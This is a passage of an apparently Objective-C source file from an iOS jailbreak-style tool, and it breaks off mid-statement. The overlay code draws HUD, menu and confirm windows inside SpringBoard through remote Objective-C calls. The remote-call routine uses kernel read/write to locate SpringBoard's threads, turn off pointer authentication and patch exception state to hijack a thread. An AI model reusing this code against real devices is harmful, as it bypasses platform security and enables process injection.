                     0, &scene) || !scene ||
        !RCDuoHudMsg(session, logger, error, session->classWindow, "alloc", 0,
                     0, 0, 0, 0, &confirmWindow) || !confirmWindow ||
        !RCDuoHudMsg(session, logger, error, confirmWindow,
                     "initWithWindowScene:", 1, scene, 0, 0, 0,
                     &confirmWindow) || !confirmWindow) {
        if (error && !*error) *error = RCError(166,
            @"overlay confirm window creation failed");
        return NO;
    }
    if (screenWidth <= 100.0) screenWidth = 390.0;
    if (screenHeight <= 100.0) screenHeight = 844.0;
    double width = MIN(300.0, screenWidth - 24.0);
    double height = MIN(310.0, screenHeight - 60.0);
    double x = (screenWidth - width) / 2.0;
    double y = (screenHeight - height) / 2.0;
    uint64_t level = 0, identifier = 0, frameValue = 0;
    double frame[4] = {x, y, width, height};
    if (!RCDuoHudMsg(session, logger, error, session->classNumber,
                     "numberWithInt:", 1, 1000003, 0, 0, 0, &level) || !level ||
        !RCDuoHudMsg(session, logger, error, confirmWindow, "setValue:forKey:",
                     2, level, session->keyWindowLevel, 0, 0, NULL) ||
        !RCDuoHudMakeValue(session, logger, error, frame, sizeof(frame),
                           session->offCGRectType, &frameValue) ||
        !RCDuoHudMsg(session, logger, error, confirmWindow,
                     "setValue:forKey:", 2, frameValue, session->keyFrame, 0, 0,
                     NULL) ||
        !RCDuoHudMsg(session, logger, error, confirmWindow, "setHidden:", 1, 1,
                     0, 0, 0, NULL)) {
        if (error && !*error) *error = RCError(166,
            @"overlay confirm window setup failed");
        return NO;
    }
    uint64_t webView = 0;
    NSString *webKind = nil;
    NSString *url = RCDuoHudAbsoluteURL(@"/ui/confirm.html");
    if (!RCDuoHudCreateWebView(session, logger, error, width, height, url,
                               confirmWindow, NO, &webView, &webKind)) {
        RCLog(logger, @"RC DUO HUD confirm WebView creation failed: %@",
              error && *error ? *error : @"probe failed");
        return NO;
    }
    if (!RCDuoHudMsg(session, logger, error, session->classString,
                     "stringWithUTF8String:", 1,
                     session->buffer + session->offConfirmTag, 0, 0, 0,
                     &identifier) || !identifier ||
        !RCDuoHudMsg(session, logger, error, confirmWindow,
                     "setAccessibilityIdentifier:", 1, identifier, 0, 0, 0,
                     NULL)) {
        if (error && !*error) *error = RCError(166,
            @"overlay confirm window tagging failed");
        return NO;
    }
    RCLog(logger,
        @"RC DUO HUD create confirm window=0x%llx scene=0x%llx frame={%.0f,%.0f,%.0f,%.0f} level=1000003 class=UIWindow webview=%@ ptr=0x%llx url=%@",
        confirmWindow, scene, x, y, width, height, webKind, webView, url);
    if (windowOut) *windowOut = confirmWindow;
    return YES;
}

static BOOL RCDuoRunHUDApply(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    krw_log_block_t logger, NSError **error) {
    uint64_t objcMsgSend = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT,
                                                         "objc_msgSend");
    uint64_t objcGetClassFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT,
                                                           "objc_getClass");
    uint64_t dlopenFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "dlopen");
    uint64_t mallocFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "malloc");
    uint64_t memsetFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "memset");
    uint64_t setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "setjmp");
    if (!setjmpFn)
        setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "_setjmp");
    uint64_t atofFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "atof");
    uint64_t colorSpaceFn = (uint64_t)(uintptr_t)dlsym(
        RTLD_DEFAULT, "CGColorSpaceCreateDeviceRGB");
    uint64_t colorCreateFn = (uint64_t)(uintptr_t)dlsym(
        RTLD_DEFAULT, "CGColorCreate");
    if (!objcMsgSend || !objcGetClassFn || !dlopenFn || !mallocFn ||
        !memsetFn || !setjmpFn || !atofFn || !colorSpaceFn ||
        !colorCreateFn) {
        if (error) *error = RCError(164,
            @"HUD overlay shared-cache call targets were unavailable");
        return NO;
    }

    RCDuoHudSession session;
    memset(&session, 0, sizeof(session));
    session.call.signer = signer;
    session.call.targetThread = targetThread;
    session.call.targetOriginalOptions = targetOriginalOptions;
    session.call.exceptionPort = exceptionPort;
    session.call.pending = pending;
    session.call.pendingActive = pendingActive;
    session.call.objcMsgSend = objcMsgSend;
    session.call.atofFn = atofFn;
    session.colorSpaceFn = colorSpaceFn;
    session.colorCreateFn = colorCreateFn;
    session.objcGetClassFn = objcGetClassFn;
    session.dlopenFn = dlopenFn;
    session.mallocFn = mallocFn;
    session.memsetFn = memsetFn;
    session.setjmpFn = setjmpFn;
    session.classApp = RCDuoClass(signer, "UIApplication");
    session.classWindow = RCDuoClass(signer, "UIWindow");
    session.classView = RCDuoClass(signer, "UIView");
    session.classLabel = RCDuoClass(signer, "UILabel");
    session.classButton = RCDuoClass(signer, "UIButton");
    session.classColor = RCDuoClass(signer, "UIColor");
    session.classFont = RCDuoClass(signer, "UIFont");
    session.classString = RCDuoClass(signer, "NSString");
    session.classNumber = RCDuoClass(signer, "NSNumber");
    session.classValue = RCDuoClass(signer, "NSValue");
    session.classURL = RCDuoClass(signer, "NSURL");
    session.classURLRequest = RCDuoClass(signer, "NSURLRequest");
    if (!session.classApp || !session.classWindow || !session.classView ||
        !session.classLabel || !session.classButton || !session.classColor ||
        !session.classFont || !session.classString || !session.classNumber ||
        !session.classValue || !session.classURL ||
        !session.classURLRequest) {
        if (error) *error = RCError(165, @"HUD UIKit class resolution failed");
        return NO;
    }

    uint64_t arguments[8] = {0};
    uint64_t buffer = 0;
    arguments[0] = RCDuoHudShadowSize;
    if (!RCDuoHudSendFn(&session, logger, error, mallocFn, arguments, 1,
                        &buffer, @"hud-malloc") || !buffer) {
        if (error && !*error) *error = RCError(166,
            @"HUD buffer allocation failed");
        return NO;
    }
    arguments[0] = buffer;
    arguments[1] = 0;
    arguments[2] = RCDuoHudShadowSize;
    if (!RCDuoHudSendFn(&session, logger, error, memsetFn, arguments, 3, NULL,
                        @"hud-memset")) return NO;
    session.buffer = buffer;
    session.call.buffer = buffer;

    if (!RCDuoHudAppendCString(&session, "KRWEngineHud",
                               &session.offHudTag) ||
        !RCDuoHudAppendCString(&session, "KRWEngineHudExit",
                               &session.offExitTag) ||
        !RCDuoHudAppendCString(&session, "KRWEngineMenu",
                               &session.offMenuTag) ||
        !RCDuoHudAppendCString(&session, "KRWEngineIcon",
                               &session.offIconTag) ||
        !RCDuoHudAppendCString(&session, "KRWEngineConfirm",
                               &session.offConfirmTag) ||
        !RCDuoHudAppendCString(&session, "H5",
                               &session.offIconTitle) ||
        !RCDuoHudAppendCString(&session, "AXUIPassiveWindow",
                               &session.offPassiveClass) ||
        !RCDuoHudAppendCString(&session, "EXIT",
                               &session.offExitTitle) ||
        !RCDuoHudAppendCString(&session, "frame", &session.offKeyFrame) ||
        !RCDuoHudAppendCString(&session, "bounds", &session.offKeyBounds) ||
        !RCDuoHudAppendCString(&session, "center", &session.offKeyCenter) ||
        !RCDuoHudAppendCString(&session, "transform",
                               &session.offKeyTransform) ||
        !RCDuoHudAppendCString(&session, "windowLevel",
                               &session.offKeyWindowLevel) ||
        !RCDuoHudAppendCString(&session, "{CGRect={CGPoint=dd}{CGSize=dd}}",
                               &session.offCGRectType) ||
        !RCDuoHudAppendCString(&session, "{CGPoint=dd}",
                               &session.offPointType) ||
        !RCDuoHudAppendCString(&session, "{CGAffineTransform=dddddd}",
                               &session.offTransformType) ||
        !RCDuoHudFlush(&session, logger, error)) {
        if (error && !*error) *error = RCError(166,
            @"HUD staging buffer overflow");
        return NO;
    }

    BOOL foundHud = NO, foundExit = NO, foundIcon = NO, foundMenu = NO;
    BOOL foundConfirm = NO;
    uint64_t hudWindow = 0, exitWindow = 0, iconWindow = 0, menuWindow = 0;
    uint64_t confirmWindow = 0, scanned = 0;
    if (!RCDuoHUDScanWindows(logger, error, &session.call, session.classApp,
                             session.classString, session.offHudTag,
                             &foundHud, &hudWindow, &scanned) ||
        !RCDuoHUDScanWindows(logger, error, &session.call, session.classApp,
                             session.classString, session.offExitTag,
                             &foundExit, &exitWindow, &scanned) ||
        !RCDuoHUDScanWindows(logger, error, &session.call, session.classApp,
                             session.classString, session.offIconTag,
                             &foundIcon, &iconWindow, &scanned) ||
        !RCDuoHUDScanWindows(logger, error, &session.call, session.classApp,
                             session.classString, session.offMenuTag,
                             &foundMenu, &menuWindow, &scanned) ||
        !RCDuoHUDScanWindows(logger, error, &session.call, session.classApp,
                             session.classString, session.offConfirmTag,
                             &foundConfirm, &confirmWindow, &scanned)) {
        return NO;
    }
    NSInteger action = gRCDuoHudAction;
    double screenWidth = gRCDuoHudScreenWidth > 100.0 ?
        gRCDuoHudScreenWidth : 390.0;
    double screenHeight = gRCDuoHudScreenHeight > 100.0 ?
        gRCDuoHudScreenHeight : 844.0;

    if (action == 2) {
        if (foundHud && !RCDuoHudMsg(&session, logger, error, hudWindow,
                                     "setHidden:", 1, 1, 0, 0, 0, NULL)) {
            return NO;
        }
        if (foundExit && !RCDuoHudMsg(&session, logger, error, exitWindow,
                                      "setHidden:", 1, 1, 0, 0, 0, NULL)) {
            return NO;
        }
        if (foundMenu && !RCDuoHudMsg(&session, logger, error, menuWindow,
                                      "setHidden:", 1, 1, 0, 0, 0, NULL)) {
            return NO;
        }
        if (foundConfirm && !RCDuoHudMsg(&session, logger, error, confirmWindow,
                                         "setHidden:", 1, 1, 0, 0, 0, NULL)) {
            return NO;
        }
        RCLog(logger,
            @"RC DUO HUD action=disable hudHidden=%d exitHidden=%d menuHidden=%d confirmHidden=%d (icon stays visible)",
            foundHud ? 1 : 0, foundExit ? 1 : 0, foundMenu ? 1 : 0,
            foundConfirm ? 1 : 0);
        return YES;
    }
    if (action == 4) {
        if (foundMenu && !RCDuoHudMsg(&session, logger, error, menuWindow,
                                      "setHidden:", 1, 1, 0, 0, 0, NULL)) {
            return NO;
        }
        if (foundConfirm && !RCDuoHudMsg(&session, logger, error, confirmWindow,
                                         "setHidden:", 1, 1, 0, 0, 0, NULL)) {
            return NO;
        }
        if (foundIcon && !RCDuoHudMsg(&session, logger, error, iconWindow,
                                      "setHidden:", 1, 1, 0, 0, 0, NULL)) {
            return NO;
        }
        RCLog(logger,
            @"RC DUO HUD action=icon-hide iconFound=%d menuFound=%d confirmFound=%d",
            foundIcon ? 1 : 0, foundMenu ? 1 : 0, foundConfirm ? 1 : 0);
        return YES;
    }
    if (action == 6) {
        if (!RCDuoHudLoadKeys(&session) &&
            !RCDuoHudEnsureKeys(&session, logger, error)) return NO;
        if (!RCDuoHudFetchStandardColors(&session, logger, error)) return NO;
        if (!foundConfirm || !confirmWindow) {
            uint64_t created = 0;
            if (!RCDuoHudCreateConfirmWindow(&session, logger, error,
                                              screenWidth, screenHeight,
                                              &created)) return NO;
            confirmWindow = created;
            foundConfirm = YES;
            gRCDuoHudConfirmWindow = created;
        } else if (confirmWindow != gRCDuoHudConfirmWindow) {
            gRCDuoHudConfirmWindow = confirmWindow;
        }
        if (!RCDuoHudMsg(&session, logger, error, confirmWindow, "setHidden:",
                         1, 0, 0, 0, 0, NULL)) return NO;
        RCLog(logger,
            @"RC DUO HUD action=confirm-show window=0x%llx level=1000003 class=UIWindow items=Respring,ExitOverlay,Cancel",
            confirmWindow);
        return YES;
    }
    if (action == 7) {
        if (foundConfirm && !RCDuoHudMsg(&session, logger, error, confirmWindow,
                                         "setHidden:", 1, 1, 0, 0, 0, NULL)) {
            return NO;
        }
        RCLog(logger, @"RC DUO HUD action=confirm-hide found=%d",
              foundConfirm ? 1 : 0);
        return YES;
    }
    if (action == 8) {
        uint64_t app = 0;
        if (!RCDuoHudMsg(&session, logger, error, session.classApp,
                         "sharedApplication", 0, 0, 0, 0, 0, &app) || !app ||
            !RCDuoHudMsg(&session, logger, error, app,
                         "terminateWithSuccess", 0, 0, 0, 0, 0, NULL)) {
            if (error && !*error) *error = RCError(166,
                @"respring (terminateWithSuccess) failed");
            return NO;
        }
        RCLog(logger, @"RC DUO HUD action=respring terminateWithSuccess sent");
        return YES;
    }
    if (action == 9) {
        if (foundConfirm && !RCDuoHudMsg(&session, logger, error, confirmWindow,
                                         "setHidden:", 1, 1, 0, 0, 0, NULL)) {
            return NO;
        }
        if (foundMenu && !RCDuoHudMsg(&session, logger, error, menuWindow,
                                      "setHidden:", 1, 1, 0, 0, 0, NULL)) {
            return NO;
        }
        if (foundIcon && !RCDuoHudMsg(&session, logger, error, iconWindow,
                                      "setHidden:", 1, 1, 0, 0, 0, NULL)) {
            return NO;
        }
        if (foundHud && !RCDuoHudMsg(&session, logger, error, hudWindow,
                                     "setHidden:", 1, 1, 0, 0, 0, NULL)) {
            return NO;
        }
        if (foundExit && !RCDuoHudMsg(&session, logger, error, exitWindow,
                                      "setHidden:", 1, 1, 0, 0, 0, NULL)) {
            return NO;
        }
        RCLog(logger,
            @"RC DUO HUD action=overlay-exit hudFound=%d exitFound=%d iconFound=%d menuFound=%d confirmFound=%d",
            foundHud ? 1 : 0, foundExit ? 1 : 0, foundIcon ? 1 : 0,
            foundMenu ? 1 : 0, foundConfirm ? 1 : 0);
        return YES;
    }
    if (action == 5) {
        if (!foundMenu || !menuWindow) {
            if (error) *error = RCError(166,
                @"overlay menu window not found; enable the overlay icon first");
            return NO;
        }
        uint64_t hiddenBefore = 0, hiddenAfter = 0;
        RCDuoHudMsg(&session, logger, error, menuWindow, "isHidden", 0, 0, 0,
                    0, 0, &hiddenBefore);
        uint64_t desiredHidden = hiddenBefore ? 0 : 1;
        if (!RCDuoHudMsg(&session, logger, error, menuWindow, "setHidden:", 1,
                         desiredHidden, 0, 0, 0, NULL)) return NO;
        if (!RCDuoHudMsg(&session, logger, error, menuWindow, "isHidden", 0, 0,
                         0, 0, 0, &hiddenAfter)) {
            hiddenAfter = desiredHidden;
        }
        RCLog(logger,
            @"RC DUO HUD action=menu-toggle menu=0x%llx hidden=%llu->%llu level=1000001 class=UIWindow",
            menuWindow, hiddenBefore, hiddenAfter);
        return YES;
    }

    if (action == 1 || action == 3) {
        if (!RCDuoHudLoadKeys(&session) &&
            !RCDuoHudEnsureKeys(&session, logger, error)) return NO;
        if (!RCDuoHudFetchStandardColors(&session, logger, error)) return NO;
        if (action == 1) {
            if (!foundHud) {
                uint64_t passive = 0;
                if (!RCDuoHUDLookupClass(logger, error, &session.call,
                                         objcGetClassFn,
                                         session.offPassiveClass, &passive) ||
                    !passive) {
                    if (error && !*error) *error = RCError(166,
                        @"AXUIPassiveWindow is unavailable in SpringBoard");
                    return NO;
                }
                session.passiveClass = passive;
                uint64_t createdWindow = 0;
                if (!RCDuoHudCreateHudWindow(&session, logger, error,
                                             &createdWindow)) return NO;
                RCDuoHudResetSessionPool(YES);
                gRCDuoHudWindow = createdWindow;
                hudWindow = createdWindow;
                foundHud = YES;
                if (!RCDuoHudLoadKeys(&session) &&
                    !RCDuoHudEnsureKeys(&session, logger, error)) return NO;
                if (!RCDuoHudFetchStandardColors(&session, logger, error)) {
                    return NO;
                }
            } else if (hudWindow != gRCDuoHudWindow) {
                RCDuoHudResetSessionPool(YES);
                gRCDuoHudWindow = hudWindow;
                if (!RCDuoHudLoadKeys(&session) &&
                    !RCDuoHudEnsureKeys(&session, logger, error)) return NO;
                if (!RCDuoHudFetchStandardColors(&session, logger, error)) {
                    return NO;
                }
            }
            if (!RCDuoHudApplyFrame(&session, logger, error, hudWindow, 0.0,
                                    0.0, screenWidth, screenHeight) ||
                !RCDuoHudMsg(&session, logger, error, hudWindow,
                             "setUserInteractionEnabled:", 1, 0, 0, 0, 0,
                             NULL) ||
                !RCDuoHudMsg(&session, logger, error, hudWindow,
                             "setMultipleTouchEnabled:", 1, 0, 0, 0, 0, NULL) ||
                !RCDuoHudMsg(&session, logger, error, hudWindow,
                             "setExclusiveTouch:", 1, 0, 0, 0, 0, NULL) ||
                !RCDuoHudMsg(&session, logger, error, hudWindow,
                             "setBackgroundColor:", 1, gRCDuoHudClearColor, 0, 0,
                             0, NULL)) {
                return NO;
            }
            if (!foundExit) {
                uint64_t createdExit = 0;
                if (!RCDuoHudCreateExitWindow(&session, logger, error,
                                              &createdExit)) return NO;
                gRCDuoHudExitWindow = createdExit;
                exitWindow = createdExit;
            } else if (exitWindow != gRCDuoHudExitWindow) {
                gRCDuoHudExitWindow = exitWindow;
            }
            if (!RCDuoHudMsg(&session, logger, error, hudWindow, "setHidden:",
                             1, 0, 0, 0, 0, NULL) ||
                !RCDuoHudMsg(&session, logger, error, exitWindow, "setHidden:",
                             1, 0, 0, 0, 0, NULL)) {
                return NO;
            }
        }
        double iconX = 0.0, iconY = 0.0;
        RCDuoHudComputeIconRect(screenWidth, screenHeight, &iconX, &iconY);
        if (!foundIcon || !iconWindow) {
            uint64_t createdIcon = 0;
            if (RCDuoHudCreateIconWindow(&session, logger, error,
                                         screenWidth, screenHeight,
                                         &createdIcon)) {
                iconWindow = createdIcon;
                foundIcon = YES;
                gRCDuoHudIconWindow = createdIcon;
            }
        } else {
            if (iconWindow != gRCDuoHudIconWindow) {
                gRCDuoHudIconWindow = iconWindow;
            }
            if (!RCDuoHudApplyFrame(&session, logger, error, iconWindow,
                                    iconX, iconY, 56.0, 56.0)) return NO;
        }
        double menuX = 0.0, menuY = 0.0, menuW = 0.0, menuH = 0.0;
        RCDuoHudComputeMenuRect(screenWidth, screenHeight, &menuX, &menuY,
                                &menuW, &menuH);
        if (!foundMenu || !menuWindow) {
            uint64_t createdMenu = 0;
            NSString *webKind = nil;
            NSError *menuError = nil;
            if (RCDuoHudCreateMenuWindow(&session, logger, &menuError,
                                         screenWidth, screenHeight,
                                         &createdMenu, &webKind)) {
                menuWindow = createdMenu;
                foundMenu = YES;
                gRCDuoHudMenuWindow = createdMenu;
            } else {
                RCLog(logger,
                    @"RC DUO HUD menu window unavailable: %@ (icon/menu will not open H5GG HTML)",
                    menuError.localizedDescription ?: @"unknown error");
            }
        } else {
            if (menuWindow != gRCDuoHudMenuWindow) {
                gRCDuoHudMenuWindow = menuWindow;
            }
            if (!RCDuoHudApplyFrame(&session, logger, error, menuWindow,
                                    menuX, menuY, menuW, menuH)) return NO;
            uint64_t subviews = 0, subviewCount = 0, firstSubview = 0;
            if (RCDuoHudMsg(&session, logger, error, menuWindow, "subviews", 0,
                            0, 0, 0, 0, &subviews) && subviews &&
                RCDuoHudMsg(&session, logger, error, subviews, "count", 0, 0, 0,
                            0, 0, &subviewCount) && subviewCount > 0 &&
                RCDuoHudMsg(&session, logger, error, subviews,
                            "firstObject", 0, 0, 0, 0, 0, &firstSubview) &&
                firstSubview) {
                (void)RCDuoHudApplyFrame(&session, logger, error, firstSubview,
                                         0.0, 0.0, menuW, menuH);
            }
        }
        if (foundMenu && !RCDuoHudMsg(&session, logger, error, menuWindow,
                                      "setHidden:", 1, 1, 0, 0, 0, NULL)) {
            return NO;
        }
        if (foundIcon && !RCDuoHudMsg(&session, logger, error, iconWindow,
                                      "setHidden:", 1, 0, 0, 0, 0, NULL)) {
            return NO;
        }
        uint64_t hudHidden = 1, exitHidden = 1, iconHidden = 1, menuHidden = 1;
        if (foundHud) {
            RCDuoHudMsg(&session, logger, error, hudWindow, "isHidden", 0, 0, 0,
                        0, 0, &hudHidden);
        }
        if (foundExit) {
            RCDuoHudMsg(&session, logger, error, exitWindow, "isHidden", 0, 0,
                        0, 0, 0, &exitHidden);
        }
        if (foundIcon) {
            RCDuoHudMsg(&session, logger, error, iconWindow, "isHidden", 0, 0,
                        0, 0, 0, &iconHidden);
        }
        if (foundMenu) {
            RCDuoHudMsg(&session, logger, error, menuWindow, "isHidden", 0, 0,
                        0, 0, 0, &menuHidden);
        }
        RCLog(logger,
            @"RC DUO HUD action=%@ hud=0x%llx hidden=%llu exit=0x%llx hidden=%llu icon=0x%llx hidden=%llu menu=0x%llx hidden=%llu screen=%.0fx%.0f base=%@",
            action == 1 ? @"enable" : @"icon-show", hudWindow, hudHidden,
            exitWindow, exitHidden, iconWindow, iconHidden, menuWindow,
            menuHidden, screenWidth, screenHeight,
            gRCDuoHudBaseURL ?: @"(default)");
        return YES;
    }

    // action == 0: commit HUD frame.
    if (!foundHud || !hudWindow) {
        RCDuoHudResetSessionPool(YES);
        gRCDuoHudWindow = 0;
        gRCDuoHudExitWindow = 0;
        gRCDuoHudMenuWindow = 0;
        gRCDuoHudIconWindow = 0;
        if (error) *error = RCError(166,
            @"HUD window not found; call h5gg.hud.enable(true) first");
        return NO;
    }
    if (hudWindow != gRCDuoHudWindow) {
        RCDuoHudResetSessionPool(YES);
        gRCDuoHudWindow = hudWindow;
    }
    if (!RCDuoHudLoadKeys(&session) &&
        !RCDuoHudEnsureKeys(&session, logger, error)) return NO;
    if (!RCDuoHudFetchStandardColors(&session, logger, error)) return NO;

    NSMutableArray<NSDictionary<NSString *, id> *> *boxes =
        [NSMutableArray array];
    NSMutableArray<NSDictionary<NSString *, id> *> *texts =
        [NSMutableArray array];
    NSMutableArray<NSDictionary<NSString *, id> *> *lines =
        [NSMutableArray array];
    for (NSDictionary<NSString *, id> *primitive in gRCDuoHudPrimitives ?: @[]) {
        NSString *kind = primitive[@"kind"];
        if ([kind isEqualToString:@"box"] && boxes.count < RCDuoHudMaxBoxes) {
            [boxes addObject:primitive];
        } else if ([kind isEqualToString:@"text"] &&
                   texts.count < RCDuoHudMaxTexts) {
            [texts addObject:primitive];
        } else if ([kind isEqualToString:@"line"] &&
                   lines.count < RCDuoHudMaxLines) {
            [lines addObject:primitive];
        }
    }
    if (gRCDuoHudLoggedWindow != hudWindow) {
        uint64_t hidden = 1, scene = 0, levelObject = 0, level = 0;
        RCDuoHudMsg(&session, logger, error, hudWindow, "isHidden", 0, 0, 0, 0,
                    0, &hidden);
        RCDuoHudMsg(&session, logger, error, hudWindow, "windowScene", 0, 0, 0,
                    0, 0, &scene);
        RCDuoHudMsg(&session, logger, error, hudWindow, "valueForKey:", 1,
                    session.keyWindowLevel, 0, 0, 0, &levelObject);
        if (levelObject) {
            RCDuoHudMsg(&session, logger, error, levelObject, "intValue", 0, 0,
                        0, 0, 0, &level);
        }
        RCLog(logger,
            @"RC DUO HUD commit hud=0x%llx hidden=%llu scene=0x%llx level=%llu boxes=%lu texts=%lu lines=%lu class=AXUIPassiveWindow",
            hudWindow, hidden, scene, level, (unsigned long)boxes.count,
            (unsigned long)texts.count, (unsigned long)lines.count);
        gRCDuoHudLoggedWindow = hudWindow;
    }
    if (!RCDuoHudRenderBoxes(&session, logger, error, boxes, hudWindow) ||
        !RCDuoHudRenderTexts(&session, logger, error, texts, hudWindow) ||
        !RCDuoHudRenderLines(&session, logger, error, lines, hudWindow)) {
        return NO;
    }
    return YES;
}

BOOL krw_duo_hud_apply(NSArray<NSDictionary<NSString *, id> *> *primitives,
                       NSInteger action, double screenWidth,
                       double screenHeight, NSString *baseURL,
                       double iconX, double iconY,
                       double menuX, double menuY,
                       double menuWidth, double menuHeight,
                       krw_log_block_t logger, NSError **error) {
    gRCDuoHudPrimitives = [primitives copy];
    gRCDuoHudAction = action;
    gRCDuoHudScreenWidth = screenWidth > 100.0 ? screenWidth : 390.0;
    gRCDuoHudScreenHeight = screenHeight > 100.0 ? screenHeight : 844.0;
    gRCDuoHudBaseURL = [baseURL copy];
    gRCDuoHudIconX = iconX;
    gRCDuoHudIconY = iconY;
    gRCDuoHudMenuX = menuX;
    gRCDuoHudMenuY = menuY;
    gRCDuoHudMenuW = menuWidth;
    gRCDuoHudMenuH = menuHeight;
    return RCRunDuoRemoteCall(RCDuoRemoteOperationHUDApply, nil, NULL, logger,
                              error);
}

static BOOL RCRunDuoRemoteCall(RCDuoRemoteOperation operation,
                               void (^progress)(NSInteger),
                               pid_t *remotePID, krw_log_block_t logger,
                               NSError **error) {
    if (gRCDuoWorkerIOQuarantined) {
        if (error) *error = RCError(2,
            @"a previous Duo call retained unsafe kernel state; reboot required");
        return NO;
    }
    if (!krw_duo_remotecall_milestone_is_supported()) {
        if (error) *error = RCError(1,
            @"RemoteCall requires a resolved Duo layout");
        return NO;
    }
    // A non-PAC arm64 process (e.g. a guest IPA executed inside ZContainer /
    // LiveContainer's LiveProcess extension) executes PACIA as a NOP. The
    // target thread state path below is the same NO_PTRAUTH conversion path
    // Cyanide TaskRop / ForceQuit use: disable user JOP on SpringBoard's
    // thread (thread_machine_flags bit 0) and reply with raw pc/lr, which the
    // kernel accepts without any PAC signature from this process. Only fall
    // back to rejecting when the target later refuses to deliver NO_PTRAUTH
    // state (error 168 below).
    uint64_t localPacSignedValue = 0;
    BOOL localPacAvailable = krw_duo_pac_self_test(&localPacSignedValue, NULL);
    if (!localPacAvailable) {
        RCLog(logger,
            @"RC DUO PAC local unavailable: PACIA produced no signature in this process (signed=0x%016llx); using NO_PTRAUTH conversion path (Cyanide TaskRop-style JOP disable + raw pc/lr)",
            localPacSignedValue);
    }
    if (!krw_is_ready()) {
        if (error) *error = RCError(2, @"KRW is not initialized");
        return NO;
    }
    if (!krw_uses_socket_carrier()) {
        if (error) *error = RCError(2,
            @"42-bit RemoteCall requires the verified socket carrier");
        return NO;
    }
    KRWInfo info = krw_info();
    // The controller and worker must use the same boot addresses. Require the
    // authenticated live worker here so each read, write, and quiesce in this
    // call reaches the worker session selected during its initialization.
    if (!gRCDuoWorkerIO || gRCDuoWorkerIO->fd < 0 ||
        gRCDuoWorkerIO->pendingScriptSequence ||
        gRCDuoWorkerIO->slide != info.kernelSlide ||
        gRCDuoWorkerIO->base != info.kernelBase) {
        if (error) *error = RCError(68,
            @"Duo RemoteCall requires an authenticated worker I/O session on this boot");
        return NO;
    }
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    NSError *operationError = nil;
    NSString *taskReason = nil;
    mach_port_t selfThreadMach = MACH_PORT_NULL;
    mach_port_t dummyThreadMach = MACH_PORT_NULL;
    mach_port_t exceptionPort = MACH_PORT_NULL;
    uint64_t selfProc = 0, selfTask = 0, selfThread = 0;
    uint64_t targetProc = 0, targetTask = 0, targetThread = 0, targetTro = 0;
    uint64_t targetListHead = 0, targetPrev = 0;
    uint32_t targetCtid = 0;
    uint32_t selfSharedCacheSlide = 0, targetSharedCacheSlide = 0;
    uint64_t dummyThread = 0, dummyTro = 0;
    uint64_t targetRopKey = 0, targetJopKey = 0;
    uint64_t targetOriginalOptions = 0;
    uint64_t targetOriginalMachineFlagsWord = 0;
    uint64_t originalActionsPointer = 0;
    uint64_t originalGuardWord = 0;
    uint64_t originalMachInfo = 0, originalCode = 0, originalASTWord = 0;
    uint64_t guardWordAddress = 0, deliverGuardWord = 0;
    uint64_t machInfoAddress = 0, codeAddress = 0, astWordAddress = 0;
    uint64_t guardCode = 0, machInfo = RCOSReasonGuard;
    uint64_t astBit = 0, astWord = 0;
    exception_mask_t masks = EXC_MASK_GUARD | EXC_MASK_BAD_ACCESS |
        EXC_MASK_BAD_INSTRUCTION | EXC_MASK_BREAKPOINT |
        EXC_MASK_ARITHMETIC;
    BOOL actionsMayBeInstalled = NO;
    BOOL inheritedStaleActions = NO;
    BOOL dummyMutexSafe = YES;
    BOOL guardPatched = NO, guardFieldsPatched = NO;
    BOOL injectionPatched = NO;
    BOOL readSessionOpen = NO, postWakeRestored = NO;
    BOOL firstExceptionReceived = NO, firstExceptionReplied = NO;
    BOOL returnExceptionReceived = NO, returnExceptionReplied = NO;
    BOOL targetParked = NO;
    BOOL postTargetQuiesced = NO;
    BOOL targetNoPtrauthEnabled = NO;
    RCDuoPACSigner pacSigner;
    RCInitializePACSigner(&pacSigner);
    RCDuoExceptionMessage firstException = {0};
    RCDuoExceptionMessage returnException = {0};
    BOOL success = NO;
    const BOOL runOverlay = operation != RCDuoRemoteOperationGetPID;
    NSString *operationName = nil;

    RCLog(logger, @"RC DUO BEGIN slide=0x%016llx", info.kernelSlide);
    if (runOverlay && progress) progress(0);
    pid_t springBoardPID = RCTargetPIDFromArguments();
    if (!RCReadSessionBegin(&operationError,
                            @"remote-call discovery")) goto cleanup;
    readSessionOpen = YES;
    if (!RCResolveProcByPID(getpid(), info.kernelSlide, &selfProc,
                            &operationError)) goto cleanup;
    if (springBoardPID > 1) {
        if (!RCResolveProcByPID(springBoardPID, info.kernelSlide,
                                &targetProc, &operationError)) goto cleanup;
    } else if (!RCResolveProcByName("SpringBoard", info.kernelSlide,
                                    &targetProc, &springBoardPID,
                                    &operationError)) {
        goto cleanup;
    }
    if (!RCDemoResolveTaskForProc(selfProc, &selfTask, &taskReason) ||
        !RCDemoResolveTaskForProc(targetProc, &targetTask, &taskReason)) {
        operationError = RCError(24,
            taskReason ?: @"process task lookup failed");
        goto cleanup;
    }
    if (!RCRead32(selfTask + o->task_shared_region_slide,
                  &selfSharedCacheSlide, &operationError,
                  @"remote-call self shared-cache slide") ||
        !RCRead32(targetTask + o->task_shared_region_slide,
                  &targetSharedCacheSlide, &operationError,
                  @"remote-call target shared-cache slide")) {
        goto cleanup;
    }
    selfThreadMach = mach_thread_self();
    if (!MACH_PORT_VALID(selfThreadMach) ||
        !RCResolvePortKobject(selfTask, selfThreadMach, &selfThread,
                              &operationError)) goto cleanup;

    if (RCDemoPIDForName("SpringBoard") != springBoardPID) {
        operationError = RCError(40,
            @"PID hash target no longer matches live SpringBoard");
        goto cleanup;
    }
    targetListHead = targetTask + o->task_threads;
    if (!RCReadPointer(targetListHead, &targetThread,
                       &operationError, @"SpringBoard first thread") ||
        !RCReadPointer(targetThread + o->thread_t_tro, &targetTro,
                       &operationError, @"SpringBoard thread_ro") ||
